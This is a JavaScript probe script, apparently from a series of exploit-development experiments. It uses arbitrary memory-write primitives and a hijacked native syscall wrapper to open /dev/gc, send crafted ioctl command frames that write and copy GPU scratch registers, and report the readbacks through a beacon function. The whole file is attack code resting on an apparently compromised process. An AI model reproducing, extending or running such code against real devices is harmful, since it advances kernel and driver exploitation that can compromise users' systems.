// probe450 — COPY_DATA immediate -> register, no 0x226e scratch dependency.
// probe449: 0x2985=0x1234 readback worked, but 0x2986 readback stayed 0x1234
// when 0x1235 was written, so the second scratch write (or the 0x2986 path) is
// suspect. The audit's immediate form is ctrl=0x00100405 (src_sel=5, dst_sel=0)
// with the literal in the src field; test it on 0x2985, then 0x2986.
// Rounds: 0 open | 1-4 imm 0x2985=0x5678 read | 5-8 imm 0x2986=0x1C01 read |
//         9 summary
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let a = 0, b = 0;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function regwriteframe(reg, value) {
  zero(F);
  write32(F + 0x30, 0xc0021000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0x80000000); write32(F + 0x3c, 0);
  write32(F + 0x04, 0xc0033700); write32(F + 0x08, 0x00100000); write32(F + 0x0c, reg);
  write32(F + 0x10, 0); write32(F + 0x14, value); write32(F + 0x18, 0); write32(F + 0x1c, 0);
}
function copyframe(ctrl, src, dst) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000); write32(F + 0x08, 0xc0044000); write32(F + 0x0c, ctrl);
  write32(F + 0x10, src); write32(F + 0x14, 0); write32(F + 0x18, dst); write32(F + 0x1c, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 10;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { copyframe(0x00100405, 0x5678, 0x2985); return [FR('iw5'), RD('if1'), CL('ic1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) { regwriteframe(0x226e, 0xBEEF); return [FR('is1'), RD('if2'), CL('ic2'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 3) { copyframe(0x00000000, 0x2985, 0x226e); return [FR('ir5'), RD('if3'), CL('ic3'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 4) return [RD('i4'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 5) { copyframe(0x00100405, 0x1C01, 0x2986); return [FR('iw6'), RD('if5'), CL('ic5'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 6) { regwriteframe(0x226e, 0xBEEF); return [FR('is2'), RD('if6'), CL('ic6'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 7) { copyframe(0x00000000, 0x2986, 0x226e); return [FR('ir6'), RD('if7'), CL('ic7'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 8) return [RD('i8'), { address: t.errno_fn, args: [], tag: 'errno' }];
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const val = () => Number((u64(ro) >> 8n) & 0xffffffffn);
  if (R === 0) { fd = n(v[1]); return false; }
  if (R === 4) { a = val(); beacon('P450A', `0x2985=0x${a.toString(16)}`); return false; }
  if (R === 8) { b = val(); beacon('P450B', `0x2986=0x${b.toString(16)}`); return false; }
  if (R === 9) { beacon('P450', `0x2985=0x${a.toString(16)}|0x2986=0x${b.toString(16)}|immOk=${a === 0x5678 ? 1 : 0},${b === 0x1C01 ? 1 : 0}`); return false; }
  return false;
}
function poc_finish() {}
